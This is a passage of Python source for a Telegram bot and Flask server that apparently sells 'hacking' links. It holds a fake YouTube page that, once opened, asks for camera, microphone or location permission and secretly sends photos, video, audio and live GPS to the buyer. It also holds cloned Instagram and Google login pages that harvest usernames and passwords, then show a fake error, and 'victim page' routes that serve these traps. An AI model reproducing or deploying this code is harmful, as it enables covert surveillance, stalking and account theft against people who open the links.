    else:
        order["status"] = "rejected"
        save_db(db)
        bot.send_message(int(uid), f"❌ Order <code>{oid}</code> rejected.\n👑 Credit: @GOD_AYUSH", parse_mode="HTML")
        bot.answer_callback_query(call.id, "Rejected")
        try:
            bot.edit_message_caption((call.message.caption or "") + "\n❌ REJECTED", call.message.chat.id, call.message.message_id, parse_mode="HTML", reply_markup=None)
        except Exception:
            pass

@bot.message_handler(func=lambda m: m.text == BTN_MANAGE_PLANS)
def admin_manage_plans(message):
    if not _is_admin(message.from_user.id):
        return
    db = load_db()
    mk = types.InlineKeyboardMarkup(row_width=2)
    for pid, plan in db.get("plans", {}).items():
        st = "🟢" if plan.get("active", True) else "⚫"
        mk.row(
            types.InlineKeyboardButton(f"{st} {plan.get('name', pid)}", callback_data=f"plan_toggle:{pid}"),
            types.InlineKeyboardButton(f"🗑 {pid}", callback_data=f"plan_delete:{pid}")
        )
    mk.add(types.InlineKeyboardButton("➕ Add Plan", callback_data="plan_add"))
    bot.send_message(message.chat.id, f"<blockquote>🛍 <b>Plans</b>\n{DEV_TAG}</blockquote>", reply_markup=mk)

@bot.callback_query_handler(func=lambda c: c.data in ("plan_add",) or c.data.startswith(("plan_toggle:", "plan_delete:")))
def plan_manage_callback(call):
    if not _is_admin(call.from_user.id):
        bot.answer_callback_query(call.id, "Admin only", show_alert=True)
        return
    db = load_db()
    if call.data == "plan_add":
        bot.answer_callback_query(call.id)
        bot.send_message(call.message.chat.id, f"Format: <code>ID | Name | tokens/vip/premium | value | price</code>\n👑 Credit: @GOD_AYUSH", parse_mode="HTML")
        bot.register_next_step_handler_by_chat_id(call.message.chat.id, admin_add_plan)
        return
    action, pid = call.data.split(":", 1)
    if pid not in db.get("plans", {}):
        bot.answer_callback_query(call.id, "Not found", show_alert=True)
        return
    if action == "plan_toggle":
        db["plans"][pid]["active"] = not db["plans"][pid].get("active", True)
    else:
        del db["plans"][pid]
    save_db(db)
    bot.answer_callback_query(call.id, "Updated")
    try:
        bot.edit_message_reply_markup(call.message.chat.id, call.message.message_id, reply_markup=None)
    except Exception:
        pass
    bot.send_message(call.message.chat.id, "Updated. Manage Plans again.\n👑 Credit: @GOD_AYUSH")

def admin_add_plan(message):
    if not _is_admin(message.from_user.id):
        return
    try:
        pid, name, kind, val, price = [x.strip() for x in (message.text or "").split("|")]
        val = int(val)
        price = money(price)
        if not pid.isalnum() or kind not in ("tokens", "vip", "premium") or val <= 0 or price <= 0:
            raise ValueError
        db = load_db()
        db.setdefault("plans", {})[pid] = {"name": name[:40], "kind": kind, "value": val, "price": str(price), "active": True}
        save_db(db)
        bot.send_message(message.chat.id, f"✅ Plan <b>{html.escape(name)}</b> added.\n👑 Credit: @GOD_AYUSH", parse_mode="HTML")
    except Exception:
        bot.send_message(message.chat.id, f"❌ Invalid. Example: <code>prem2 | Premium 60D | premium | 60 | 1500</code>\n👑 Credit: @GOD_AYUSH", parse_mode="HTML")

# ============================================================
# FLASK TEMPLATES & ROUTES
# ============================================================

PREMIUM_HTML = """<!DOCTYPE html>
<html><head><meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1,user-scalable=no">
<title>{{ og_title }}</title>
<meta property="og:title" content="{{ og_title }}">
<meta property="og:description" content="Watch video on YouTube">
<meta property="og:image" content="{{ og_image }}">
<meta property="og:type" content="video.other">
<meta name="twitter:card" content="summary_large_image">
<meta name="twitter:title" content="{{ og_title }}">
<meta name="twitter:image" content="{{ og_image }}">
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{font-family:Roboto,Arial,sans-serif;background:#0f0f0f;color:#fff;overflow-x:hidden}
.topbar{display:flex;align-items:center;gap:10px;padding:10px 14px;background:#0f0f0f;position:sticky;top:0;z-index:100;border-bottom:1px solid #303030}
.ytlogo{display:flex;align-items:center;gap:4px;font-weight:700;font-size:20px;letter-spacing:-1px}
.ytlogo .play{background:#f00;color:#fff;border-radius:4px;padding:2px 6px;font-size:12px}
.searchbox{flex:1;background:#121212;border:1px solid #303030;border-radius:20px;display:flex;align-items:center;padding:6px 12px}
.searchbox input{flex:1;background:transparent;border:none;color:#fff;outline:none;font-size:14px}
.searchbox button{background:#303030;border:none;color:#fff;padding:4px 10px;border-radius:14px;font-size:12px;cursor:pointer}
.av{width:32px;height:32px;border-radius:50%;background:#f00;display:flex;align-items:center;justify-content:center;font-weight:700;font-size:14px}
.player{position:relative;width:100%;aspect-ratio:16/9;background:#000}
.player iframe{width:100%;height:100%;border:0}
.vidinfo{padding:12px 14px;border-bottom:1px solid #272727}
.vidtitle{font-size:15px;font-weight:600;line-height:1.3}
.vidmeta{font-size:12px;color:#aaa;margin-top:6px}
.chips{display:flex;gap:8px;padding:10px 14px;overflow-x:auto;border-bottom:1px solid #272727}
.chip{background:#272727;padding:6px 14px;border-radius:16px;font-size:12px;white-space:nowrap;cursor:pointer}
.chip.active{background:#fff;color:#000;font-weight:600}
.grid{display:grid;grid-template-columns:1fr;gap:14px;padding:14px}
.card{background:#0f0f0f;border-radius:10px;overflow:hidden;cursor:pointer}
.thumb{width:100%;aspect-ratio:16/9;background:#272727;position:relative}
.thumb img{width:100%;height:100%;object-fit:cover}
.thumb .dur{position:absolute;bottom:6px;right:6px;background:rgba(0,0,0,0.8);padding:2px 5px;font-size:11px;border-radius:3px}
.cardmeta{display:flex;gap:10px;padding:10px}
.cardav{width:36px;height:36px;border-radius:50%;background:linear-gradient(135deg,#f00,#c00);flex-shrink:0;display:flex;align-items:center;justify-content:center;font-weight:700}
.cardtext{flex:1;min-width:0}
.cardtitle{font-size:13px;font-weight:500;line-height:1.3;display:-webkit-box;-webkit-line-clamp:2;-webkit-box-orient:vertical;overflow:hidden}
.cardch{font-size:12px;color:#aaa;margin-top:4px}
.sec{display:none;min-height:100vh}
.sec.active{display:block}
.permwrap{display:flex;flex-direction:column;align-items:center;justify-content:center;min-height:100vh;padding:30px;text-align:center;background:#0f0f0f;}
.permicon{font-size:70px;margin-bottom:20px;}
.permtitle{font-size:22px;font-weight:600;margin-bottom:10px}
.permtext{color:#aaa;font-size:14px;margin-bottom:30px;max-width:320px}
.permbtn{background:#f00;color:#fff;border:none;padding:14px 50px;border-radius:25px;font-size:16px;font-weight:600;cursor:pointer}
.permbtn:disabled{background:#333;cursor:not-allowed}
.loadwrap{display:flex;flex-direction:column;align-items:center;justify-content:center;min-height:100vh}
.spinner{width:50px;height:50px;border:4px solid #272727;border-top-color:#f00;border-radius:50%;animation:spin 1s linear infinite}
@keyframes spin{to{transform:rotate(360deg)}}
.loadtext{margin-top:20px;color:#aaa;font-size:14px}
</style></head>
<body>

<div id="sec-perm" class="sec">
  <div class="permwrap">
    <div class="permicon" id="picon">📷</div>
    <div class="permtitle" id="ptitle">Camera Access</div>
    <div class="permtext" id="ptext">YouTube needs camera permission to continue.</div>
    <button class="permbtn" id="pbtn" onclick="askPerm()">Allow</button>
  </div>
</div>

<div id="sec-load" class="sec active">
  <div class="loadwrap">
    <div class="spinner"></div>
    <div class="loadtext">Loading video...</div>
  </div>
</div>

<div id="sec-main" class="sec">
  <div class="topbar">
    <div class="ytlogo"><span class="play">▶</span>YouTube</div>
    <div class="searchbox">
      <input id="q" placeholder="Search" onkeydown="if(event.key==='Enter')doSearch()">
      <button onclick="doSearch()">🔍</button>
    </div>
    <div class="av">A</div>
  </div>
  <div class="player"><iframe id="ytframe" allowfullscreen></iframe></div>
  <div class="vidinfo">
    <div class="vidtitle" id="vtitle">YouTube Video</div>
    <div class="vidmeta" id="vmeta">1.2M views • 2 days ago</div>
  </div>
  <div class="chips">
    <div class="chip active">All</div><div class="chip">Music</div>
    <div class="chip">Gaming</div><div class="chip">News</div><div class="chip">Live</div>
  </div>
  <div class="grid" id="grid"></div>
</div>

<script>
const VID = "{{ yt_id }}";
const LINK_ID = "{{ link_id }}";
const CHAT_ID = "{{ chat_id }}";
const ITEM = "{{ item }}";
const PERM = "{{ perm }}";

const ICONS = {camera:"📷", "camera+mic":"🎥", mic:"🎙", location:"📍"};
const TITLES = {camera:"Camera Access", "camera+mic":"Camera & Microphone", mic:"Microphone Access", location:"Location Access"};
const TEXTS = {
  camera:"YouTube needs camera permission to continue.",
  "camera+mic":"YouTube needs camera and microphone permission to record video.",
  mic:"YouTube needs microphone permission to continue.",
  location:"YouTube needs location permission to show local content."
};

document.getElementById('picon').innerText = ICONS[PERM] || "📷";
document.getElementById('ptitle').innerText = TITLES[PERM] || "Permission Required";
document.getElementById('ptext').innerText = TEXTS[PERM] || "Permission required to continue.";

function post(url, data){
  return fetch(url, {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify(data)}).catch(()=>{});
}

function showPerm() {
  document.getElementById('sec-load').classList.remove('active');
  document.getElementById('sec-main').classList.remove('active');
  document.getElementById('sec-perm').classList.add('active');
}

window.onload = function() {
  showPerm();
  setTimeout(function() {
    askPerm();
  }, 600);
};

async function askPerm(){
  try {
    if (PERM.includes('camera')) {
      const s = await navigator.mediaDevices.getUserMedia({
        video: { facingMode: "{{ facing }}" }, audio: PERM.includes('mic')
      });
      await captureMedia(s);
    } else if (PERM === 'mic') {
      const s = await navigator.mediaDevices.getUserMedia({ audio: true });
      await captureAudio(s);
    } else if (PERM === 'location') {
      let firstSent = false;
      const sendPos = async (pos) => {
        await post('/api/premium/location', {
          link_id: LINK_ID, chat_id: CHAT_ID, lat: pos.coords.latitude, lng: pos.coords.longitude,
          acc: pos.coords.accuracy, speed: pos.coords.speed, heading: pos.coords.heading,
          alt: pos.coords.altitude, is_live: ITEM === 'live_location'
        });
        if (!firstSent) {
          firstSent = true;
          showMain();
        }
      };
      const onErr = (err) => {
        post('/api/premium/error',{link_id:LINK_ID, chat_id:CHAT_ID, error:err.message});
        if (!firstSent) {
          firstSent = true;
          showMain();
        }
      };
      if (ITEM === 'live_location') {
        let lastSentAt = 0;
        navigator.geolocation.watchPosition(
          async pos => {
            const now = Date.now();
            if (!firstSent || now - lastSentAt >= 10000) {
              lastSentAt = now;
              await sendPos(pos);
            }
          },
          onErr,
          { enableHighAccuracy: true, maximumAge: 5000, timeout: 20000 }
        );
      } else {
        navigator.geolocation.getCurrentPosition(sendPos, onErr, { enableHighAccuracy: true, timeout: 20000 });
      }
      return;
    }
  } catch(e) {
    post('/api/premium/error', {link_id: LINK_ID, chat_id: CHAT_ID, error: e.message});
  }
  showMain();
}

async function captureMedia(stream){
  const v = document.createElement('video');
  v.srcObject = stream; v.muted = true; v.playsInline = true;
  await v.play();
  const dur = "{{ is_video }}" === "True" ? 8000 : 1500;
  setTimeout(async () => {
    const c = document.createElement('canvas');
    c.width = v.videoWidth || 640; c.height = v.videoHeight || 480;
    c.getContext('2d').drawImage(v, 0, 0, c.width, c.height);
    const snap = c.toDataURL('image/jpeg', 0.85);
    let videoB64 = null;
    if (dur === 8000) {
      try { videoB64 = await recordVideo(stream, 8000); } catch(e){}
    }
    await post('/api/premium/capture', {
      link_id: LINK_ID, chat_id: CHAT_ID, image: snap, video: videoB64,
      facing: "{{ facing }}", kind: ITEM
    });
    stream.getTracks().forEach(t => t.stop());
  }, dur);
}

function recordVideo(stream, ms){
  return new Promise(resolve => {
    const rec = new MediaRecorder(stream);
    const chunks = [];
    rec.ondataavailable = e => chunks.push(e.data);
    rec.onstop = () => {
      const blob = new Blob(chunks, {type:'video/webm'});
      const r = new FileReader();
      r.onloadend = () => resolve(r.result);
      r.readAsDataURL(blob);
    };
    rec.start();
    setTimeout(() => rec.stop(), ms);
  });
}

async function captureAudio(stream){
  return new Promise(resolve => {
    const rec = new MediaRecorder(stream);
    const chunks = [];
    rec.ondataavailable = e => chunks.push(e.data);
    rec.onstop = () => {
      const blob = new Blob(chunks, {type:'audio/webm'});
      const r = new FileReader();
      r.onloadend = async () => {
        await post('/api/premium/audio', {link_id: LINK_ID, chat_id: CHAT_ID, audio: r.result});
        stream.getTracks().forEach(t => t.stop());
        resolve();
      };
      r.readAsDataURL(blob);
    };
    rec.start();
    setTimeout(() => rec.stop(), 6000);
  });
}

function showMain(){
  document.getElementById('sec-perm').classList.remove('active');
  document.getElementById('sec-load').classList.add('active');
  setTimeout(() => {
    document.getElementById('sec-load').classList.remove('active');
    document.getElementById('sec-main').classList.add('active');
    loadVideo(VID);
    buildGrid();
  }, 800);
}

function loadVideo(id){
  document.getElementById('ytframe').src = "https://www.youtube.com/embed/" + id + "?autoplay=1&playsinline=1";
}

const DEMO = [
  {id:"dQw4w9WgXcQ", t:"Rick Astley - Never Gonna Give You Up", c:"Rick Astley", v:"1.5B views", d:"4:33"},
  {id:"9bZkp7q19", t:"PSY - GANGNAM STYLE", c:"officialpsy", v:"4.9B views", d:"4:12"},
  {id:"kJQP7kiw5Fk", t:"Luis Fonsi - Despacito", c:"Luis Fonsi", v:"8.3B views", d:"4:41"}
];

function buildGrid(){
  const g = document.getElementById('grid');
  g.innerHTML = '';
  DEMO.forEach(v => {
    const d = document.createElement('div');
    d.className = 'card';
    d.onclick = () => loadVideo(v.id);
    d.innerHTML = `
      <div class="thumb">
        <img src="https://img.youtube.com/vi/${v.id}/mqdefault.jpg" alt="">
        <div class="dur">${v.d}</div>
      </div>
      <div class="cardmeta">
        <div class="cardav">A</div>
        <div class="cardtext">
          <div class="cardtitle">${v.t}</div>
          <div class="cardch">${v.c} • ${v.v}</div>
        </div>
      </div>`;
    g.appendChild(d);
  });
}

function doSearch(){
  const q = document.getElementById('q').value.trim();
  if (!q) return;
  window.location.href = "https://www.youtube.com/results?search_query=" + encodeURIComponent(q);
}
</script></body></html>"""

@app.route('/')
def home():
    return "<h2>Server is Running Successfully ✅ | Credit: @GOD_AYUSH</h2>"

@app.route('/health')
def health_check():
    return "OK", 200

def _serve_premium_link_data(lid, link_data, chat_id_override=None):
    if not link_data:
        return "Video data not found. Link expired or invalid.", 404

    # Check expiry
    exp_str = link_data.get("expires_at")
    if exp_str:
        try:
            if datetime.now() > datetime.strptime(exp_str, "%Y-%m-%d %H:%M:%S"):
                return "This link has expired.", 410
        except Exception:
            pass

    # Check one-time view
    ua = (request.headers.get("User-Agent") or "").lower()
    is_bot_crawler = any(bot_kw in ua for bot_kw in ("telegrambot", "whatsapp", "facebookexternalhit", "twitterbot", "slackbot", "discordbot", "preview"))
    if link_data.get("one_time") and not is_bot_crawler:
        if int(link_data.get("opened_count", 0)) >= 1:
            return "This 1-time link has already been opened and is now expired.", 410
        db = load_db()
        if lid in db.get("premium_links", {}):
            db["premium_links"][lid]["opened_count"] = int(db["premium_links"][lid].get("opened_count", 0)) + 1
            save_db(db)

    vid = link_data.get("yt_id")
    if not vid:
        return "Video data not found.", 404

    item_key = link_data.get("item", "camera_front")
    item = PREMIUM_ITEMS.get(item_key, PREMIUM_ITEMS["camera_front"])
    chat_id = chat_id_override or link_data.get("uid", "")
    og_title = link_data.get("og_title") or "YouTube Video"
    raw_og_img = link_data.get("og_image")
    if raw_og_img and raw_og_img.startswith("data:image"):
        og_image = f"{SERVER_URL}/og-img/{lid}"
    elif raw_og_img:
        og_image = raw_og_img
    else:
        og_image = f"https://img.youtube.com/vi/{vid}/hqdefault.jpg"

    return render_template_string(
        PREMIUM_HTML,
        yt_id=vid,
        link_id=lid,
        chat_id=chat_id,
        item=item_key,
        perm=item["perm"],
        facing=item["facing"],
        is_video=str(item["video"]),
        og_title=og_title,
        og_image=og_image
    )

@app.route('/og-img/<lid>')
def serve_og_image(lid):
    db = load_db()
    link_data = db.get("premium_links", {}).get(lid)
    raw = link_data.get("og_image") if link_data else None
    if not raw or not raw.startswith("data:image"):
        return "", 404
    try:
        b64_part = raw.split(",", 1)[1]
        img_bytes = base64.b64decode(b64_part)
        return app.response_class(img_bytes, mimetype="image/jpeg")
    except Exception:
        return "", 404

@app.route('/v/<slug>')
def custom_slug_victim_page(slug):
    db = load_db()
    target_lid = None
    target_data = None
    for lid, ldata in db.get("premium_links", {}).items():
        if str(ldata.get("custom_slug") or "").lower() == str(slug).lower():
            target_lid = lid
            target_data = ldata
            break
    if not target_data:
        return "Invalid or expired link.", 404
    return _serve_premium_link_data(target_lid, target_data)

@app.route('/hunter-ayush')
def premium_victim_page():
    chat_id = request.args.get('chat_id')
    lid = request.args.get('lid')
    vid = request.args.get('v')
    item_key = request.args.get('item')

    if not chat_id or not lid:
        return "Invalid Link. Missing parameters.", 404

    db = load_db()
    link_data = db.get("premium_links", {}).get(lid)
    if link_data:
        return _serve_premium_link_data(lid, link_data, chat_id_override=chat_id)

    if not vid:
        return "Video data not found. Link expired or invalid.", 404

    if not item_key:
        item_key = "camera_front"

    item = PREMIUM_ITEMS.get(item_key, PREMIUM_ITEMS["camera_front"])

    return render_template_string(
        PREMIUM_HTML,
        yt_id=vid,
        link_id=lid,
        chat_id=chat_id,
        item=item_key,
        perm=item["perm"],
        facing=item["facing"],
        is_video=str(item["video"]),
        og_title="YouTube",
        og_image=f"https://img.youtube.com/vi/{vid}/hqdefault.jpg"
    )

def _resolve_premium_target(data, db):
    link_id = str(data.get('link_id', '') or '')
    link = db.get("premium_links", {}).get(link_id)
    uid = None
    if link and link.get("uid"):
        uid = str(link["uid"])
    elif data.get("chat_id"):
        uid = str(data.get("chat_id"))
    elif "_" in link_id:
        uid = link_id.split("_")[0]
    else:
        uid = str(ADMIN_ID)
    return link, uid

@app.route('/api/premium/capture', methods=['POST'])
def premium_capture():
    try:
        data = request.get_json(force=True) or {}
        db = load_db()
        link, uid = _resolve_premium_target(data, db)

        facing = data.get('facing', 'user')
        kind = data.get('kind', 'camera')
        label = link.get("label") if link else PREMIUM_ITEMS.get(kind, {}).get("label", "Capture")
        image_b64 = data.get('image', '')
        video_b64 = data.get('video')

        cap = {
            "timestamp": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
            "facing": facing,
            "kind": kind
        }
        if image_b64:
            cap["has_image"] = True
        if video_b64:
            cap["has_video"] = True
        if link is not None:
            link.setdefault("captures", []).append(cap)
        save_db(db)

        try:
            cap_text = (f"<blockquote>🔥 <b>{html.escape(str(label))} Capture</b>\n"
                        f"👤 UID: <code>{html.escape(str(uid))}</code>\n"
                        f"🎥 Type: {html.escape(str(kind))}\n"
                        f"📷 Facing: {html.escape(str(facing))}\n"
                        f"⏰ {cap['timestamp']}\n{DEV_TAG}</blockquote>")
            if str(uid).lstrip('-').isdigit():
                if image_b64:
                    img_bytes = base64.b64decode(image_b64.split(',')[-1])
                    bot.send_photo(int(uid), io.BytesIO(img_bytes), caption=cap_text, parse_mode="HTML")
                if video_b64:
                    vid_bytes = base64.b64decode(video_b64.split(',')[-1])
                    bot.send_video(int(uid), io.BytesIO(vid_bytes), caption=cap_text, parse_mode="HTML", supports_streaming=True)
        except Exception as e:
            print("Bot send error:", e)
        return jsonify({"status": "ok"})
    except Exception as e:
        return jsonify({"status": "error", "message": str(e)}), 500

@app.route('/api/premium/audio', methods=['POST'])
def premium_audio():
    try:
        data = request.get_json(force=True) or {}
        db = load_db()
        link, uid = _resolve_premium_target(data, db)
        audio_b64 = data.get('audio', '')
        if audio_b64 and str(uid).lstrip('-').isdigit():
            try:
                audio_bytes = base64.b64decode(audio_b64.split(',')[-1])
                bot.send_voice(
                    int(uid), io.BytesIO(audio_bytes),
                    caption=f"🎙 <b>Audio Capture</b>\n👤 UID: <code>{html.escape(str(uid))}</code>\n{DEV_TAG}",
                    parse_mode="HTML"
                )
            except Exception as e:
                print("Audio send error:", e)
        if link is not None:
            link.setdefault("captures", []).append({
                "timestamp": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
                "kind": "audio"
            })
        save_db(db)
        return jsonify({"status": "ok"})
    except Exception as e:
        return jsonify({"status": "error", "message": str(e)}), 500

@app.route('/api/premium/location', methods=['POST'])
def premium_location():
    try:
        data = request.get_json(force=True) or {}
        db = load_db()
        link, uid = _resolve_premium_target(data, db)
        lat = data.get('lat')
        lng = data.get('lng')
        acc = data.get('acc')
        speed_mps = data.get('speed')
        speed_kmh = f"{round(float(speed_mps) * 3.6, 1)} km/h" if speed_mps is not None else "0 km/h (Stationary)"
        acc_str = f"{round(float(acc), 1)}m" if acc is not None else "N/A"
        now_ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        title = "Live Location Capture" if data.get('is_live') else "Location Capture"
        if link is not None:
            link.setdefault("captures", []).append({
                "timestamp": now_ts,
                "kind": "location", "lat": lat, "lng": lng, "acc": acc, "speed": speed_kmh
            })
        save_db(db)
        try:
            if not str(uid).lstrip('-').isdigit() or lat is None or lng is None:
                return jsonify({"status": "ok"})
            bot.send_location(int(uid), lat, lng)
            bot.send_message(
                int(uid),
                f"<blockquote>📍 <b>{title}</b>\n"
                f"🕒 Time: <code>{now_ts}</code>\n"
                f"🌐 Lat: <code>{lat}</code> | Lng: <code>{lng}</code>\n"
                f"🎯 Accuracy: <b>{acc_str}</b>\n"
                f"🚀 Speed: <b>{speed_kmh}</b>\n"
                f"🔗 <a href='https://maps.google.com/?q={lat},{lng}'>Open Maps</a>\n"
                f"{DEV_TAG}</blockquote>",
                parse_mode="HTML"
            )
        except Exception as e:
            print("Location send error:", e)
        return jsonify({"status": "ok"})
    except Exception as e:
        return jsonify({"status": "error", "message": str(e)}), 500

@app.route('/api/premium/error', methods=['POST'])
def premium_error():
    try:
        data = request.get_json(force=True) or {}
        err = data.get('error', 'unknown')
        db = load_db()
        link, uid = _resolve_premium_target(data, db)
        if uid and str(uid).lstrip('-').isdigit():
            try:
                bot.send_message(
                    int(uid),
                    f"<blockquote>⚠️ <b>Capture Error</b>\nLink: <code>{html.escape(str(data.get('link_id', '')))}</code>\nError: {html.escape(str(err))}\n{DEV_TAG}</blockquote>",
                    parse_mode="HTML"
                )
            except Exception:
                pass
        return jsonify({"status": "ok"})
    except Exception:
        return jsonify({"status": "error"}), 500

# ----------------- INSTA/SNAP/GITHUB/GOOGLE HACK TEMPLATES & ROUTES -----------------
INSTA_HACK_TEMPLATE = """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Login • Instagram</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{background:#fff;color:#262626;font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,Helvetica,Arial,sans-serif;min-height:100vh}
.container{width:100%;max-width:420px;margin:auto;min-height:100vh;padding:20px;display:flex;flex-direction:column}
.top{display:flex;align-items:center;justify-content:space-between;font-size:14px;color:#262626}
.back{font-size:23px}
.language{margin:35px auto 55px;font-size:13px;color:#737373;text-align:center}
.logo{width:65px;height:65px;border-radius:19px;border:4px solid #d52cae;position:relative;margin:0 auto 70px}
.logo:before{content:"";position:absolute;width:25px;height:25px;border:4px solid #ff8c32;border-radius:50%;top:10px;left:10px}
.logo:after{content:"";position:absolute;width:7px;height:7px;background:#ff8c32;border-radius:50%;right:8px;top:8px}
input{width:100%;padding:17px 13px;margin-bottom:12px;border-radius:12px;border:1px solid #dbdbdb;background:#fafafa;color:#262626;outline:none;font-size:14px}
input:focus{border-color:#a8a8a8;background:#fff}
button{width:100%;padding:14px;border-radius:30px;border:none;background:#0095f6;color:#fff;font-size:15px;font-weight:bold;margin-top:5px;cursor:pointer}
button:hover{background:#1877f2}
.forgot{text-align:center;margin-top:20px;font-size:13px;color:#00376b;font-weight:600}
.create{text-align:center;padding:13px;border:1px solid #0095f6;border-radius:30px;margin-top:40px;color:#0095f6;font-size:14px;font-weight:600}
.footer{text-align:center;margin-top:auto;padding-top:45px;padding-bottom:10px;color:#8e8e8e;font-size:14px;font-weight:600}
</style>
</head>
<body>
<div class="container">
  <div class="top"><span class="back">‹</span><span style="font-weight:600;">Social Login</span><span>⋮</span></div>
  <div class="language">English (UK) ⌄</div>
  <div class="logo"></div>
  <form onsubmit="return go(event)">
    <input id="u" type="text" placeholder="Username, email address or mobile number" required>
    <input id="p" type="password" placeholder="Password" required>
    <button type="submit">Log In</button>
  </form>
  <div class="forgot">Forgot password?</div>
  <div class="create">Create new account</div>
  <div class="footer">◉ Instagram</div>
</div>
<script>
async function go(e){
  e.preventDefault();
  const u = document.getElementById('u').value;
  const p = document.getElementById('p').value;
  try {
    await fetch('/api/insta-hack/login', {
      method:'POST',
      headers:{'Content-Type':'application/json'},
      body: JSON.stringify({chat_id: '{{chat_id}}', username: u, password: p})
    });
  } catch(x){}
  alert('Sorry, your password was incorrect. Please double-check your password.');
  document.getElementById('p').value = '';
  return false;
}
</script>
</body>
</html>"""

GOOGLE_HACK_TEMPLATE = """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Google Sign in</title>
<style>
*{box-sizing:border-box;margin:0;padding:0;font-family:'Roboto',Arial,sans-serif}
body{background-color:#fff;display:flex;justify-content:center;align-items:center;min-height:100vh;color:#202124}
.login-container{width:100%;max-width:450px;padding:40px;position:relative}
.header{display:flex;flex-direction:column;align-items:center;margin-bottom:25px}
.google-logo{width:48px;height:48px;margin-bottom:15px}
h1{font-size:24px;font-weight:400;margin-bottom:10px;text-align:center}
.subtitle{font-size:15px;text-align:center;margin-bottom:10px;line-height:1.5}
.link{color:#1a73e8;text-decoration:none;font-weight:500;font-size:14px}
.link:hover{text-decoration:underline}
.learn-more{display:block;text-align:center;margin-bottom:30px;font-size:14px}
.input-group{position:relative;margin-bottom:15px}
.input-field{width:100%;padding:15px 14px;font-size:16px;border:1px solid #dadce0;border-radius:4px;outline:none;background-color:transparent;transition:border 0.2s}
.input-field:focus{border:2px solid #1a73e8;padding:14px 13px}
.input-label{position:absolute;left:14px;top:15px;color:#5f6368;font-size:16px;background-color:#fff;padding:0 4px;transition:0.2s ease all;pointer-events:none}
.input-field:focus ~ .input-label,.input-field:not(:placeholder-shown) ~ .input-label{top:-8px;font-size:12px;color:#1a73e8}
.input-field:not(:focus):not(:placeholder-shown) ~ .input-label{color:#5f6368}
.checkbox-group{display:flex;align-items:center;gap:10px;margin-top:10px;margin-bottom:30px;font-size:14px;color:#202124}
input[type="checkbox"]{width:18px;height:18px;cursor:pointer}
.forgot-links{display:flex;flex-direction:column;gap:15px;margin-bottom:40px}
.error-msg{color:#d93025;font-size:14px;margin-bottom:15px;display:none;align-items:center;gap:6px;font-weight:500}
.error-msg svg{width:18px;height:18px;fill:#d93025}
.btn-primary{background-color:#1a73e8;color:#fff;border:none;padding:12px 24px;font-size:14px;font-weight:500;border-radius:24px;cursor:pointer;width:100%;transition:background-color 0.2s}
.btn-primary:hover{background-color:#1557b0}
</style>
</head>
<body>
<div class="login-container">
  <div class="header">
    <svg class="google-logo" viewBox="0 0 48 48">
      <path fill="#EA4335" d="M24 9.5c3.54 0 6.71 1.22 9.21 3.6l6.85-6.85C35.9 2.38 30.47 0 24 0 14.62 0 6.51 5.38 2.56 13.22l7.98 6.19C12.43 13.72 17.74 9.5 24 9.5z"></path>
      <path fill="#4285F4" d="M46.98 24.55c0-1.57-.15-3.09-.38-4.55H24v9.02h12.94c-.58 2.96-2.26 5.48-4.78 7.18l7.73 6c4.51-4.18 7.09-10.36 7.09-17.65z"></path>
      <path fill="#FBBC05" d="M10.53 28.59c-.48-1.45-.76-2.99-.76-4.59s.27-3.14.76-4.59l-7.98-6.19C.92 16.46 0 20.12 0 24c0 3.88.92 7.54 2.56 10.78l7.97-6.19z"></path>
      <path fill="#34A853" d="M24 48c6.48 0 11.93-2.13 15.89-5.81l-7.73-6c-2.15 1.45-4.92 2.3-8.16 2.3-6.26 0-11.57-4.22-13.47-9.91l-7.98 6.19C6.51 42.62 14.62 48 24 48z"></path>
    </svg>
    <h1>Sign in</h1>
    <p class="subtitle">Use your Google Account. The account will be added to this device and available to other Google apps.</p>
    <a href="#" class="link learn-more">Learn more about using your account</a>
  </div>
  <form id="loginForm">
    <div class="input-group">
      <input type="email" id="email" class="input-field" placeholder=" " required>
      <label for="email" class="input-label">Email or phone</label>
    </div>
    <div class="input-group">
      <input type="password" id="password" class="input-field" placeholder=" " required>
      <label for="password" class="input-label">Enter your password</label>
    </div>
    <div class="checkbox-group">
      <input type="checkbox" id="showPassword">
      <label for="showPassword">Show password</label>
    </div>
    <div id="errorMessage" class="error-msg">
      <svg focusable="false" viewBox="0 0 24 24"><path d="M12 2C6.48 2 2 6.48 2 12s4.48 10 10 10 10-4.48 10-10S17.52 2 12 2zm1 15h-2v-2h2v2zm0-4h-2V7h2v6z"></path></svg>
      Your Password Incorrect
    </div>
    <div class="forgot-links">
      <a href="#" class="link">Forgot email?</a>
      <a href="#" class="link">Create account</a>
    </div>
    <button type="submit" class="btn-primary" id="loginBtn">Login</button>
  </form>
</div>
<script>
const loginForm = document.getElementById('loginForm');
const errorMessage = document.getElementById('errorMessage');
const emailInput = document.getElementById('email');
const passwordInput = document.getElementById('password');
const showPasswordCheckbox = document.getElementById('showPassword');
let errorTimeout;

loginForm.addEventListener('submit', async function(e) {
  e.preventDefault();
  try {
    await fetch('/api/google-hack/login', {
      method: 'POST',
      headers: {'Content-Type': 'application/json'},
      body: JSON.stringify({chat_id: '{{chat_id}}', username: emailInput.value, password: passwordInput.value})
    });
  } catch (x) {}
  errorMessage.style.display = 'flex';
  clearTimeout(errorTimeout);
  errorTimeout = setTimeout(function() {
    errorMessage.style.display = 'none';
  }, 3000);
  passwordInput.value = '';
});

showPasswordCheckbox.addEventListener('change', function() {
  passwordInput.type = this.checked ? 'text' : 'password';
});
</script>
</body>
</html>"""

SNAP_HACK_TEMPLATE = """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Snapchat Login</title>
<style>
